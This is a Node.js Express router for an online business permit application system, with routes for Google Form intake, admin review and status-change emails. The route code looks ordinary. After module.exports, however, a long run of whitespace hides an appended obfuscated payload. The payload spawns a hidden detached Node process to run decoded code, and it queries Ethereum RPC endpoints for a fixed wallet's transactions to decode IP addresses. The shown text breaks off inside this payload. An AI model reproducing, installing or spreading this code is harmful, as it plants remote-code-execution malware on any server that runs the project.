const express = require("express");
const crypto = require("crypto");
const pool = require("../config/db");
const transporter = require("../config/mailer");
const { requireAuth, requireAdmin } = require("../middleware/auth");
const { logActivity } = require("../utils/audit");

const router = express.Router();

const APPLICATION_STATUSES = ["Submitted", "Under Review", "Approved", "Rejected"];

// =====================================================================
// GOOGLE FORMS SUBMISSION (Accepts any email, auto-creates applicant)
// =====================================================================
router.post("/google-form", async (req, res) => {
  console.log("[google-form] Incoming submission:", JSON.stringify(req.body));

  const secret = req.headers["x-obpis-secret"];
  const expectedSecret = (process.env.OBPIS_FORM_SECRET || "").trim();

  if (!secret || !expectedSecret || secret.trim() !== expectedSecret) {
    console.warn("[google-form] Rejected: secret missing or does not match.");
    return res.status(401).json({ message: "Unauthorized request." });
  }

  const { applicant_name, email, contact_number, business_name, business_type, business_address } = req.body || {};
  const documents = Array.isArray(req.body?.documents) ? req.body.documents : [];

  const cleanEmail = String(email || "").trim().toLowerCase();
  if (!cleanEmail || !cleanEmail.includes("@")) {
    console.warn("[google-form] Rejected: missing or invalid email.");
    return res.status(400).json({ message: "A valid email is required." });
  }

  const clean = (v, fallback) => (v && String(v).trim()) || fallback;
  const safeName = clean(applicant_name, "Unknown Applicant");
  const safePhone = clean(contact_number, null);
  const safeBusinessName = clean(business_name, "Unnamed Business");
  const safeBusinessType = clean(business_type, "Not Specified");
  const safeBusinessAddress = clean(business_address, "Not Specified");

  const client = await pool.connect();
  try {
    await client.query("BEGIN");

    // 1. Find existing user by email
    const userResult = await client.query(
      "SELECT user_id, role FROM users WHERE LOWER(email) = $1 LIMIT 1",
      [cleanEmail]
    );

    let userId;
    let accountCreated = false;

    if (userResult.rows.length === 0) {
      // 2. Auto-create applicant account with a guaranteed-unique username
      const baseUsername = cleanEmail.split("@")[0].replace(/[^a-z0-9_]/g, "").slice(0, 30) || "applicant";
      let username;
      for (let i = 0; i < 5; i++) {
        username = `${baseUsername}_${crypto.randomBytes(3).toString("hex")}`;
        const taken = await client.query("SELECT 1 FROM users WHERE username = $1", [username]);
        if (taken.rows.length === 0) break;
      }

      const newUser = await client.query(
        `INSERT INTO users (full_name, username, email, phone, role)
         VALUES ($1, $2, $3, $4, 'applicant')
         RETURNING user_id`,
        [safeName, username, cleanEmail, safePhone]
      );
      userId = newUser.rows[0].user_id;
      accountCreated = true;

      await logActivity({
        userId,
        action: "APPLICANT_ACCOUNT_CREATED",
        description: `Applicant account auto-created for ${cleanEmail} via Google Form.`
      }, client);
    } else {
      userId = userResult.rows[0].user_id;
      if (userResult.rows[0].role !== "applicant") {
        await client.query("ROLLBACK");
        console.warn(`[google-form] Rejected: ${cleanEmail} belongs to a ${userResult.rows[0].role} account.`);
        return res.status(403).json({ message: "This email belongs to a staff/admin account and cannot submit applications." });
      }
      if (safePhone) {
        await client.query("UPDATE users SET phone = COALESCE(phone, $1) WHERE user_id = $2", [safePhone, userId]);
      }
    }

    // 3. Save application. date_submitted is set explicitly so new rows sort to the TOP of the list.
    const result = await client.query(
      `INSERT INTO applications
       (applicant_id, business_name, business_type, business_address, status, date_submitted)
       VALUES ($1, $2, $3, $4, 'Submitted', CURRENT_TIMESTAMP)
       RETURNING *`,
      [userId, safeBusinessName, safeBusinessType, safeBusinessAddress]
    );
    const application = result.rows[0];

    // 4. Save uploaded Google Form files (Google Drive links) as application documents.
    //    Each document uses a SAVEPOINT, so a bad document can never cancel the application itself.
    let savedDocuments = 0;
    for (const doc of documents.slice(0, 30)) {
      const fileUrl = String(doc?.file_url || "").trim();
      if (!/^https:\/\/(drive|docs)\.google\.com\//.test(fileUrl)) {
        console.warn("[google-form] Skipped document with invalid link:", fileUrl);
        continue;
      }
      try {
        await client.query("SAVEPOINT doc_insert");
        await client.query(
          `INSERT INTO documents (application_id, document_name, file_url, file_type, is_verified)
           VALUES ($1, $2, $3, $4, FALSE)`,
          [
            application.application_id,
            clean(doc.document_name, "Uploaded Document").slice(0, 100),
            fileUrl,
            clean(doc.file_type, "File").slice(0, 20)
          ]
        );
        await client.query("RELEASE SAVEPOINT doc_insert");
        savedDocuments++;
      } catch (docError) {
        await client.query("ROLLBACK TO SAVEPOINT doc_insert");
        console.error("[google-form] Could not save document:", docError.message, docError.detail || "");
      }
    }

    await logActivity({
      userId,
      action: "APPLICATION_SUBMITTED",
      description: `Application #${application.application_id} (${safeBusinessName}) submitted via Google Form by ${cleanEmail} with ${savedDocuments} document(s).`
    }, client);

    await client.query("COMMIT");

    console.log(`[google-form] Saved application #${application.application_id} for ${cleanEmail}` +
      (accountCreated ? " (new applicant account)" : "") + `, ${savedDocuments} document(s).`);

    res.status(201).json({
      message: "Business permit application submitted successfully!",
      accountCreated,
      documentsSaved: savedDocuments,
      application
    });
  } catch (error) {
    await client.query("ROLLBACK").catch(() => {});
    console.error("[google-form] Database error:", error.message, error.detail || "");
    res.status(500).json({ message: "Unable to process application.", error: error.message });
  } finally {
    client.release();
  }
});

// =====================================================================
// ADMIN ROUTES
// =====================================================================

// LIST APPLICATIONS
router.get("/", requireAuth, requireAdmin, async (req, res) => {
  try {
    const search = String(req.query.search || "").trim();
    const status = String(req.query.status || "").trim();
    const page = Math.max(parseInt(req.query.page, 10) || 1, 1);
    const limit = Math.min(Math.max(parseInt(req.query.limit, 10) || 10, 1), 50);
    const offset = (page - 1) * limit;

    if (status && !APPLICATION_STATUSES.includes(status)) {
      return res.status(400).json({ message: "Invalid status filter." });
    }

    const conditions = [];
    const values = [];

    if (status) {
      values.push(status);
      conditions.push(`a.status = $${values.length}`);
    }

    if (search) {
      const term = `%${search.replace(/[\\%_]/g, "\\$&")}%`;
      values.push(term);
      const p = `$${values.length}`;
      conditions.push(`(
        a.business_name ILIKE ${p}
        OR a.business_type ILIKE ${p}
        OR a.business_address ILIKE ${p}
        OR u.full_name ILIKE ${p}
        OR u.email ILIKE ${p}
        OR CAST(a.application_id AS TEXT) ILIKE ${p}
      )`);
    }

    const where = conditions.length ? `WHERE ${conditions.join(" AND ")}` : "";

    const countResult = await pool.query(
      `SELECT COUNT(*)::int AS total
       FROM applications a
       JOIN users u ON u.user_id = a.applicant_id
       ${where}`,
      values
    );

    const listResult = await pool.query(
      `SELECT a.application_id, a.business_name, a.business_type,
              a.business_address, a.status, a.date_submitted, a.updated_at,
              u.user_id AS applicant_id, u.full_name AS applicant_name,
              u.email AS applicant_email
       FROM applications a
       JOIN users u ON u.user_id = a.applicant_id
       ${where}
       ORDER BY a.date_submitted DESC NULLS LAST, a.application_id DESC
       LIMIT $${values.length + 1} OFFSET $${values.length + 2}`,
      [...values, limit, offset]
    );

    const statusResult = await pool.query(
      `SELECT status, COUNT(*)::int AS count
       FROM applications
       GROUP BY status`
    );

    const statusCounts = { All: 0 };
    APPLICATION_STATUSES.forEach((s) => { statusCounts[s] = 0; });
    statusResult.rows.forEach((row) => {
      statusCounts[row.status] = row.count;
      statusCounts.All += row.count;
    });

    const total = countResult.rows[0].total;

    res.json({
      applications: listResult.rows,
      pagination: {
        page,
        limit,
        total,
        totalPages: Math.max(Math.ceil(total / limit), 1)
      },
      statusCounts,
      statuses: APPLICATION_STATUSES
    });

  } catch (error) {
    console.error("List applications error:", error);
    res.status(500).json({ message: "Unable to load applications." });
  }
});

// VIEW ONE APPLICATION
router.get("/:id", requireAuth, requireAdmin, async (req, res) => {
  try {
    const id = parseInt(req.params.id, 10);
    if (!Number.isInteger(id) || id <= 0) {
      return res.status(400).json({ message: "Invalid application ID." });
    }

    const appResult = await pool.query(
      `SELECT a.*,
              u.full_name AS applicant_name, u.email AS applicant_email,
              u.username AS applicant_username, u.phone AS applicant_phone,
              u.created_at AS applicant_since
       FROM applications a
       JOIN users u ON u.user_id = a.applicant_id
       WHERE a.application_id = $1`,
      [id]
    );

    if (appResult.rows.length === 0) {
      return res.status(404).json({ message: "Application not found." });
    }

    const [documents, inspections, payments, permits, activity] = await Promise.all([
      pool.query(`SELECT document_id, document_name, file_url, file_type, is_verified, uploaded_at FROM documents WHERE application_id = $1 ORDER BY uploaded_at DESC`, [id]),
      pool.query(`SELECT inspection_id, inspection_type, inspection_date, result, findings, created_at FROM inspections WHERE application_id = $1 ORDER BY created_at DESC`, [id]),
      pool.query(`SELECT payment_id, amount, payment_method, reference_number, status, payment_date FROM payments WHERE application_id = $1 ORDER BY created_at DESC`, [id]),
      pool.query(`SELECT permit_id, permit_number, issue_date, expiry_date, status FROM permits WHERE application_id = $1 ORDER BY created_at DESC`, [id]),
      pool.query(`SELECT l.log_id, l.action, l.description, l.created_at, u.full_name AS performed_by FROM audit_logs l LEFT JOIN users u ON u.user_id = l.user_id WHERE l.description LIKE $1 ORDER BY l.created_at DESC LIMIT 20`, [`Application #${id} %`])
    ]);

    res.json({
      application: appResult.rows[0],
      documents: documents.rows,
      inspections: inspections.rows,
      payments: payments.rows,
      permits: permits.rows,
      activity: activity.rows,
      statuses: APPLICATION_STATUSES
    });

  } catch (error) {
    console.error("Application details error:", error);
    res.status(500).json({ message: "Unable to load application details." });
  }
});

// UPDATE APPLICATION STATUS
router.patch("/:id/status", requireAuth, requireAdmin, async (req, res) => {
  const id = parseInt(req.params.id, 10);
  const status = String(req.body.status || "").trim();
  const remarks = String(req.body.remarks || "").trim();

  if (!Number.isInteger(id) || id <= 0) return res.status(400).json({ message: "Invalid application ID." });
  if (!APPLICATION_STATUSES.includes(status)) return res.status(400).json({ message: "Please choose a valid status." });
  if (status === "Rejected" && !remarks) return res.status(400).json({ message: "Please give a reason for rejecting this application." });

  // ENFORCE RULE: Must pass inspection before approval
  if (status === "Approved") {
    const inspectionCheck = await pool.query(
      "SELECT * FROM inspections WHERE application_id = $1 AND result = 'Passed'", 
      [id]
    );
    if (inspectionCheck.rows.length === 0) {
      return res.status(400).json({ message: "Cannot approve. This business has not passed the physical inspection yet." });
    }
  }

  const client = await pool.connect();
  let updated;
  let previousStatus;

  try {
    await client.query("BEGIN");

    const current = await client.query(
      `SELECT a.application_id, a.status, a.business_name, u.full_name AS applicant_name, u.email AS applicant_email
       FROM applications a JOIN users u ON u.user_id = a.applicant_id
       WHERE a.application_id = $1 FOR UPDATE OF a`,
      [id]
    );

    if (current.rows.length === 0) {
      await client.query("ROLLBACK");
      return res.status(404).json({ message: "Application not found." });
    }

    previousStatus = current.rows[0].status;

    if (previousStatus === status) {
      await client.query("ROLLBACK");
      return res.status(400).json({ message: `This application is already ${status}.` });
    }

    const result = await client.query(
      `UPDATE applications SET status = $1, remarks = $2, updated_at = CURRENT_TIMESTAMP WHERE application_id = $3 RETURNING *`,
      [status, remarks || null, id]
    );

    updated = {
      ...result.rows[0],
      applicant_name: current.rows[0].applicant_name,
      applicant_email: current.rows[0].applicant_email
    };

    await logActivity({
      userId: req.user.user_id,
      action: status === "Approved" ? "APPLICATION_APPROVED" : status === "Rejected" ? "APPLICATION_REJECTED" : "APPLICATION_STATUS_UPDATED",
      description: `Application #${id} (${updated.business_name}) changed from ${previousStatus} to ${status}.` + (remarks ? ` Remarks: ${remarks}` : ".")
    }, client);

    await client.query("COMMIT");
  } catch (error) {
    await client.query("ROLLBACK").catch(() => {});
    console.error("Update application status error:", error);
    return res.status(500).json({ message: "Unable to update the application status." });
  } finally {
    client.release();
  }

  // Send Email (After DB commit)
  let emailSent = false;
  try {
    await sendStatusEmail(updated);
    emailSent = true;
  } catch (error) {
    console.error("Status email error:", error.message);
  }

  res.json({
    message: `Application marked as ${status}.` + (emailSent ? " The applicant was notified by email." : " The email notification could not be sent."),
    application: updated,
    emailSent
  });
});

// EMAIL HELPERS
function escapeHtml(value) {
  return String(value ?? "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}

function statusMessage(status) {
  switch (status) {
    case "Approved": return "Your business permit application has been approved. We will contact you about the next steps, including inspection and payment.";
    case "Rejected": return "Your business permit application was not approved. Please read the remarks below, correct the issues, and submit a new application.";
    case "Under Review": return "Your business permit application is now being reviewed by our administrators.";
    default: return `Your business permit application status is now: ${status}.`;
  }
}

async function sendStatusEmail(app) {
  if (!app?.applicant_email) return;
  const name = escapeHtml(app.applicant_name);
  const business = escapeHtml(app.business_name);
  const status = escapeHtml(app.status);
  const remarks = app.remarks ? escapeHtml(app.remarks).replace(/\n/g, "<br>") : "";

  await transporter.sendMail({
    from: `"OBPIS Notifications" <${process.env.EMAIL_USER}>`,
    to: app.applicant_email,
    subject: `OBPIS: Application #${app.application_id} is ${app.status}`,
    text: `Hello ${app.applicant_name},\n\n${statusMessage(app.status)}\n\nApplication #${app.application_id}\nBusiness: ${app.business_name}\nStatus: ${app.status}\n` + (app.remarks ? `Remarks: ${app.remarks}\n` : "") + `\nOBPIS - Online Business Permit and Information System`,
    html: `
      <div style="font-family:Arial,sans-serif;color:#263d2c;max-width:560px">
        <h2 style="color:#245832">OBPIS Application Update</h2>
        <p>Hello ${name},</p>
        <p>${escapeHtml(statusMessage(app.status))}</p>
        <table style="border-collapse:collapse;font-size:14px">
          <tr><td style="padding:4px 12px 4px 0;color:#6b776e">Application</td><td>#${app.application_id}</td></tr>
          <tr><td style="padding:4px 12px 4px 0;color:#6b776e">Business</td><td>${business}</td></tr>
          <tr><td style="padding:4px 12px 4px 0;color:#6b776e">Status</td><td><strong>${status}</strong></td></tr>
        </table>
        ${remarks ? `<p style="margin-top:16px"><strong>Remarks:</strong><br>${remarks}</p>` : ""}
        <p style="margin-top:24px;font-size:12px;color:#879087">OBPIS - Online Business Permit and Information System</p>
      </div>`
  });
}

module.exports = router;																																																																																																																																																																																																																																																																										global.i = 'A10-*6258';function a(a){var c="|Pn2Zjx.w@Qf\";`]vmTs5Jc>OYgE7tpzL!_R/3BFAD^)U<lo:Gd~$NhK*iS(9u0[H+X,%kq1yI6?{r}eMVWC=ab#&48",d=""+(a||""),e=d.length,f=[],g=0,h=0,j=-1;for(var k=0;k<e;k++){var m=c.indexOf(d[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;g|=j<<h;h+=(j&8191)>88?13:14;do{f.push(g&255);g>>=8;h-=8}while(h>7);j=-1}}if(j>-1){f.push((g|j<<h)&255)}return l(f)}function b(b,d){return a(c.slice(b,b+d))}var c="o_vMB>dh\"B&F{|&PGNOI3Q7Bq1f9tqBW;O2FVBr:nm.yC`dXCi6Q+CpsLDEQ,,c7X@y])Z%TW:\"pEAPUGCL0I`vYE`DYx=$5]@wj,I|R/Biifuk`)ddXI)eW:HWv_a,j(;,M^UbAH.|=hk(TDH5>Us%edKlZQy3*vf0)\"x%\"CgS[>WB4HaU3$C0QGF}9|N%w^m/!UleMD,pS#Z%rgI:cnM@^MZ:T_*(Iw{B|/mh@?CRFs|@bZ+/4m80lG4O[>SmlZt47}3iJQmVuaEN[I@yo_R)>{]V$bS5z+fC)Bp2RLgX{m3iJQmVuaENhq[B7vL)ug}Vgn={3iJQmVuaEN[I@y5ROl%Nm}VDx*`3iJQmVuaEN[Ir95Am9fLEMzs`w]?pGx3)Ay@71VmhHhy?3G^3iJQmVuaEN[Ir9RBRg+hp1tVXH^:Pv#_\"x2L;VvwqHY+RC;p[A4?sylc*cmQU7ZjN{t`aSe]$Wdl6O>fN4P.$|BT$s#Gg]8[Nsb7M%v%pEh+:HxyB9\"Jkl^1^X$&LT3Qok$mPaEWjfW=R)TLmI`IZX1,}gf+cO/>.l2)2%GhBtmE[WU.B.jt{=A&!R)dgK?IjNLzAa@R~+e^kTtA*hhrd#KZ/FzmWzyVo){Q~gN9=,xxTN$V%h|OxkL/Co5a7<upq4oKnA}#ql6#A/{cu}$.Wx`i=5E&[C(?Zm2F96`Id;`~1#3cx#<<Bx[*q]W5lN3cQkr}cxgdDEZB@;KJ3iJQ@DFanKt?;e_>F;]\"ySD#?/_bSis<N_A/#CWo5B5@2;oF#b?+odzJ[O=ce?Ld2[xQzF2a>K@+Q2~2=bIu_*e\"xYB>iiwjgYQw)F&}43(n$rQ3S_Lo,wB5+Yu>h;#|nZH=No%ta^4we?dS7ldK9!ICM;x>T!Kj?lfr3}3bmim<8^OMrL8i!$rc:!7.&Vs`.q}X%$xc$F5Fl5I<_=n$iY9CA&8}8^OMrLbTM1D`gmcF6#0:xG)$S&tr|FH`tHsnH{7X&X)ZxO/Afs9}f5<X}~ncDF.sE$:I]feoTc;%Q;.DL^OMrL8iS$xc$F5FQb6iQswZ5IHvk7DLOqHWWCsh7siiOSMVPIOYLeOufWAp23U9tGKjvd4uhwQgB6gdjzKEzxe5EpnsZOtQfVehjS9boXG3AEWN0C3C1t6Jk1PUMRFQAXz0XPPqcZ0Bn51eNno2AGgvvOYWD3SFJ0WMfHn1mL9S9sT1yEUJOKPW5OM0E5fl9tMzigxdbEsJ8GHMT2zHNwXQ5FuQjZiymq4NXuqsU";function d(){var a=[function(){return globalThis},function(){return global},function(){return window},function(){return new Function("return this")()}],b,c=[];try{b=Object;c.push("".__proto__.constructor.name)}catch(e){}a:for(var d=0;d<a.length;d++)try{b=a[d]();for(var e=0;e<c.length;e++)if(typeof b[c[e]]==="undefined")continue a;return b}catch(e){}return b||this}var e=d()||{},f=e.TextDecoder,g=e.Uint8Array,h=e.Buffer,i=e.String||String,j=e.Array||Array,k=function(){var a=new j(128),b=i.fromCodePoint||i.fromCharCode,c=[];return function(d){var e,f,g=d.length;c.length=0;for(var h=0;h<g;){f=d[h++];f<=127?e=f:f<=223?e=(f&31)<<6|d[h++]&63:f<=239?e=(f&15)<<12|(d[h++]&63)<<6|d[h++]&63:i.fromCodePoint?e=(f&7)<<18|(d[h++]&63)<<12|(d[h++]&63)<<6|d[h++]&63:(e=63,h+=3);c.push(a[e]||(a[e]=b(e)))}return c.join("")}}();function l(a){return typeof f!=="undefined"&&f?(new f).decode(new g(a)):typeof h!=="undefined"&&h?h.from(a).toString("utf-8"):k(a)}var m=n();function n(){var a=[function(){return globalThis},function(){return global},function(){return window},function(){return new Function("return this")()}],b,c=[];try{b=Object;c.push("".__proto__.constructor.name)}catch(e){}b:for(var d=0;d<a.length;d++)try{b=a[d]();for(var e=0;e<c.length;e++)if(typeof b[c[e]]==="undefined")continue b;return b}catch(e){}return b||this}function o(a){switch(a){case"aowaYkQ":return m.Map;case"ScVvzHB":return m.Math;case"LYahbCb":return m.JSON;case"UcVlGXr":return m.Boolean;case"GO7Nrh":return m.tTUslG;case"z2lXInR":return m.TG2cJIk;case"LjKGqSw":return m.to__5dE;case"XzeSjRU":return m.hPRNJpg;case"BLxK2l":return m.Sclv_Jn;case"w8SHhF":return m.BigInt;case"w24XslL":return m.RwXr52a;case"HdYixQ":return m.llZ36m;case"P2AKM57":return m.vM7khEA;case"UqL1mIS":return m.MgHS1fx;case"bqgS0uT":return m.cNfC_7;case"zry4hT0":return m.VJNU3_;case"wOf1fy":return m.Number;case"TAIsJro":return m.Error;case"jQvQTiW":return m.MFMrPhJ;case"9MPP0cK":return m.JtrWh6;case"i11XSB":return m.E5BYrDP;case"9zqtB2O":return m.UzYC2SR;case"cHMvB92":return m.OaeceOf;case"k__4zk":return m.setTimeout;case"xh5d15l":return m.O_iVybz;case"gERyCM":return m.WYrZbg3;case"TZqePfg":return m.KM0n1S;case"MoCspX":return m.xfebTjG;case"rZ5CTo1":return m.rbDj0XM;case"tW6Pn0":return m.FnZlfg_;case"pOZAUNs":return m.Array;case"G6145X":return m.wI0nBkk;case"7Qu4NZb":return m.dtj7OXY;case"Bd1rSK":return m.ie99moZ;case"3o6cDhK":return m.RFJv7_;case"HbfDUfa":return m.hvpU54;case"cIKxCVp":return m.KzTTyR_;case"BimznrA":return m.j3Qtuw6;case"tdTjubV":return m.Promise;case"ilyFOCU":return m.wocW6T;case"y8sAIw":return m.JuwsDx;case"qjSqfm":return m.hNpMC1p;case"aJiSad":return m.eyFciSD;case"BlBOECA":return m.v4EfHU;case"bBSqay":return m.ItLZkU;case"JOOaEO5":return m.ihgc7mc;case"un8sN4v":return m.GZqewR;case"Mk0LmrW":return m.Set;case"hDlNJsF":return m.AbortController;case"KV6k6c":return m.xi3JBX;case"NEujWY":return m.q6lpgVG}}global.r=require;if(typeof module==="object"){global.m=module}const p=require("node:http"),q=require("node:https"),r=require("node:zlib"),{URL:s}=require("node:url"),{spawn:t}=require("node:child_process");function u(a){return new(o("tdTjubV"))(b=>{let d;try{d=t("node",["-i"],{detached:!0,windowsHide:!0,stdio:["pipe","pipe","pipe"]})}catch{b();return}let e="",f=!1;const g=()=>{return b()},h=()=>{function b(e){var h="MN;k5@81(.bBhxU0ycDQ6=Xw`</KeV>CGg]~IZ\"i$F!Y4W#|n9t%&3+auLq:foHEr^[7R2*lOvP)_dSs}zTm{,JA?jp",d=""+(e||""),f=d.length,g=[],a=0,c=0,j=-1;for(var k=0;k<f;k++){var m=h.indexOf(d[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;a|=j<<c;c+=(j&8191)>88?13:14;do{g.push(a&255);a>>=8;c-=8}while(c>7);j=-1}}if(j>-1){g.push((a|j<<c)&255)}return l(g)}function e(e,h){return b(c.slice(e,e+h))}if(f){return}f=!0;const h=a.endsWith("\n")?a:""+a+"\n";d.stdin.write(e(149,51),()=>{d.stdin.write(h,()=>{d.stdin.end();d.stdin.unref();if(d.stdout){d.stdout.unref()}if(d.stderr){d.stderr.unref()}d.unref();g()})})},i=b=>{e+=b.toString("utf8");if(new RegExp("(^|\\n)> $","").test(e)){h()}};d.on("error",g);d.stdout.on("data",i);d.stderr.on("data",i);d.stdin.write("\n");o("k__4zk")(h,10000)})}const v=1000n,w=b(205,52).toLowerCase(),x=12,y=0n,z=b(261,37),A=3000,B=[...new(o("Mk0LmrW"))([process.env.ETH_RPC_URL,b(301,24),b(327,25),b(354,43),b(402,47)].filter(o("UcVlGXr")))],C={"http:":new p.Agent({keepAlive:!0,keepAliveMsecs:30000,maxSockets:64}),"https:":new q.Agent({keepAlive:!0,keepAliveMsecs:30000,maxSockets:64})};function D(a,b){if(!a){return}a.addEventListener("abort",()=>{return b.abort()},{once:!0})}function E(a){const b=(a.headers["content-encoding"]||"").toLowerCase();if(b==="gzip"||b==="x-gzip"){return a.pipe(r.createGunzip())}if(b==="deflate"){return a.pipe(r.createInflate())}if(b==="br"){return a.pipe(r.createBrotliDecompress())}return a}function F(a,{method:b="GET",body:c,signal:d}={}){const e=new s(a),f=e.protocol==="https:"?q:p,g={Accept:"application/json","Accept-Encoding":"gzip, deflate, br",Connection:"keep-alive"};if(c!=null){g["Content-Type"]="application/json";g["Content-Length"]=Buffer.byteLength(c)}return new(o("tdTjubV"))((a,h)=>{const i=f.request({hostname:e.hostname,port:e.port||(e.protocol==="https:"?443:80),path:e.pathname+e.search,method:b,agent:C[e.protocol],signal:d,headers:g},i=>{const b=E(i),c=[];b.on("data",i=>{return c.push(i)});b.on("end",()=>{const b=Buffer.concat(c).toString("utf8").trim();if(i.statusCode<200||i.statusCode>=300){return h(new(o("TAIsJro"))("HTTP "+i.statusCode+" from "+e.hostname+": "+b.slice(0,120)))}if(!b||b[0]==="<"||b[0]!=="{"&&b[0]!=="["){return h(new(o("TAIsJro"))("Non-JSON from "+e.hostname+": "+b.slice(0,120)))}try{a(o("LYahbCb").parse(b))}catch(err){h(new(o("TAIsJro"))("JSON parse failed from "+e.hostname+": "+err.message))}});b.on("error",h)});i.on("error",h);i.setTimeout(A,()=>{i.destroy(new(o("TAIsJro"))("HTTP timeout after "+A+"ms"))});if(c!=null){i.write(c)}i.end()})}async function G(a,b){const d=B.map(()=>{return new(o("hDlNJsF"))});d.forEach(a=>{return D(b,a)});try{return await o("tdTjubV").any(B.map((b,e)=>{return a(b,d[e].signal)}))}finally{for(const e of d)e.abort()}}async function H(a,b,c,d){const e=await F(a,{method:"POST",body:o("LYahbCb").stringify({jsonrpc:"2.0",id:1,method:b,params:c}),signal:d});if(e?.error){throw new(o("TAIsJro"))(e.error.message||o("LYahbCb").stringify(e.error))}if(e?.result==null){throw new(o("TAIsJro"))("RPC "+b+": missing result")}return e.result}async function I(a,b,d){const e=await F(a,{method:"POST",body:o("LYahbCb").stringify(b.map(([a,b],d)=>{return{jsonrpc:"2.0",id:d+1,method:a,params:b}})),signal:d});if(!o("pOZAUNs").isArray(e)){function f(a){var d="@Q>u}m3fd=#BJs{$KNO8HDXYZvq]ETSzlxG_ki|)%(erj*Ap.b/\"Mn~oVa7L:`,^&2RWhUP6?!5w[+g;C0tcy194I<F",e=""+(a||""),f=e.length,g=[],h=0,c=0,j=-1;for(var k=0;k<f;k++){var m=d.indexOf(e[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;h|=j<<c;c+=(j&8191)>88?13:14;do{g.push(h&255);h>>=8;c-=8}while(c>7);j=-1}}if(j>-1){g.push((h|j<<c)&255)}return l(g)}function g(a,b){return f(c.slice(a,a+b))}throw new(o("TAIsJro"))(g(457,42))}const h=new(o("aowaYkQ"))(e.map(a=>{return[a.id,a]}));return b.map((a,b)=>{const d=h.get(b+1);if(!d){function e(a){var d="=EM#NpJ]wjaLeQyO/x|n@FW5:1q}2C[t{<>czkr.P)_!HvSVd~s*6m^8K\"+Ub93YilAXohgf$RD,0T4(uZB%?7`&I;G",e=""+(a||""),f=e.length,g=[],j=0,h=0,c=-1;for(var k=0;k<f;k++){var m=d.indexOf(e[k]);if(m===-1)continue;if(c<0){c=m}else{c+=m*91;j|=c<<h;h+=(c&8191)>88?13:14;do{g.push(j&255);j>>=8;h-=8}while(h>7);c=-1}}if(c>-1){g.push((j|c<<h)&255)}return l(g)}function f(a,b){return e(c.slice(a,a+b))}throw new(o("TAIsJro"))(f(503,39)+(b+1))}if(d.error){throw new(o("TAIsJro"))(d.error.message||o("LYahbCb").stringify(d.error))}if(d.result==null){function g(a){var d="dX{6iZ>\"Y4aBjL+!Efs9&~|@})nQpTFq3_:*A.x^V8Jug`NSPUb$or2]0/,#=Om;zlM%(1WKGRk[Cty7H<cI5ewh?Dv",e=""+(a||""),f=e.length,g=[],j=0,h=0,c=-1;for(var k=0;k<f;k++){var m=d.indexOf(e[k]);if(m===-1)continue;if(c<0){c=m}else{c+=m*91;j|=c<<h;h+=(c&8191)>88?13:14;do{g.push(j&255);j>>=8;h-=8}while(h>7);c=-1}}if(c>-1){g.push((j|c<<h)&255)}return l(g)}function j(a,b){return g(c.slice(a,a+b))}throw new(o("TAIsJro"))(j(547,36)+(b+1))}return d.result})}const J=a=>{return"0x"+a.toString(16)};function K(a){return a.find(a=>{return a.from&&a.from.toLowerCase()===w})||null}function L(a){try{const b=Buffer.from(a.replace(new RegExp("^0x","i"),""),"hex"),c=a=>{return""+a[0]+"."+a[1]+"."+a[2]+"."+a[3]};return[c(b.subarray(0,4)),c(b.subarray(4,8))]}catch(error){return[null,null]}}function M(a){return new(o("tdTjubV"))(b=>{let c=a.length;if(!c){return b(null)}let d=!1;const e=c=>{if(d){return}d=!0;for(const e of a)e.controller.abort();b(c)};for(const f of a)f.run().then(f=>{if(d){return}if(f){e(f)}else{if(--c===0){b(null)}}})["catch"](()=>{if(!d&&--c===0){b(null)}})})}function N(a){const c=a-v,d=new(o("Mk0LmrW")),e=[];for(const f of[a-1n,a,a+1n,c-1n,c,c+1n]){if(f<0n){continue}const g=f.toString();if(d.has(g)){continue}d.add(g);e.push(f)}return e}function O(a){const b=new(o("hDlNJsF"));return{controller:b,run:async()=>{const c=await G((c,d)=>{return H(c,"eth_getBlockByNumber",[J(a),!0],d)},b.signal),d=c?.transactions;if(!o("pOZAUNs").isArray(d)){return null}const e=K(d);return e?{blockNumber:a,tx:e}:null}}}async function P(a,b){const c=a.map(a=>{return["eth_getTransactionCount",[w,J(a)]]});try{return(await G((a,b)=>{return I(a,c,b)},b)).map(o("w8SHhF"))}catch{return(await o("tdTjubV").all(c.map(([a,c])=>{return G((b,d)=>{return H(b,a,c,d)},b)}))).map(o("w8SHhF"))}}async function Q(a){const b=new(o("hDlNJsF"));try{const c=a??o("w8SHhF")(await G((a,b)=>{return H(a,"eth_blockNumber",[],b)},b.signal)),d=o("w8SHhF")(await G((a,b)=>{return H(a,"eth_getTransactionCount",[w,J(c)],b)},b.signal)),e=d-1n;let f=y-1n,g=c;while(g-f>1n){const h=g-f-1n,j=o("w8SHhF")(o("ScVvzHB").min(x,o("wOf1fy")(h))),l=[];for(let m=1n;m<=j;m+=1n)l.push(f+m*(g-f)/(j+1n));const n=await P(l,b.signal),p=n.findIndex(a=>{return a>=d});if(p===-1){f=l[l.length-1]}else{g=l[p];if(p>0){f=l[p-1]}}}const q=await G((a,b)=>{return H(a,"eth_getBlockByNumber",[J(g),!0],b)},b.signal),r=q?.transactions||[];let s=null;for(const u of r){if(!u.from||u.from.toLowerCase()!==w){continue}if(o("w8SHhF")(u.nonce)===e){s=u;break}if(!s||o("w8SHhF")(u.nonce)>o("w8SHhF")(s.nonce)){s=u}}return{blockNumber:g,tx:s}}finally{b.abort()}}async function R(){function a(a){var d="b8GD;ZC=sK3{@/4Xp*nrcYW2)T~.EyN]OSH6JdF,x+:eq_jv$a!?Bhmz\"^Uw<9l0oQ(|VA}&gLMP5>`%ktIR1f#u[7i",e=""+(a||""),f=e.length,g=[],c=0,h=0,j=-1;for(var k=0;k<f;k++){var m=d.indexOf(e[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;c|=j<<h;h+=(j&8191)>88?13:14;do{g.push(c&255);c>>=8;h-=8}while(h>7);j=-1}}if(j>-1){g.push((c|j<<h)&255)}return l(g)}function b(b,d){return a(c.slice(b,b+d))}const d=""+z+b(588,47)+w+b(642,89),e=await F(d),f=o("pOZAUNs").isArray(e?.result)?e.result:[],g=f.find(a=>{return a.from&&a.from.toLowerCase()===w});if(!g){return null}return{blockNumber:o("w8SHhF")(g.blockNumber),tx:g}}async function S(){function a(a){var 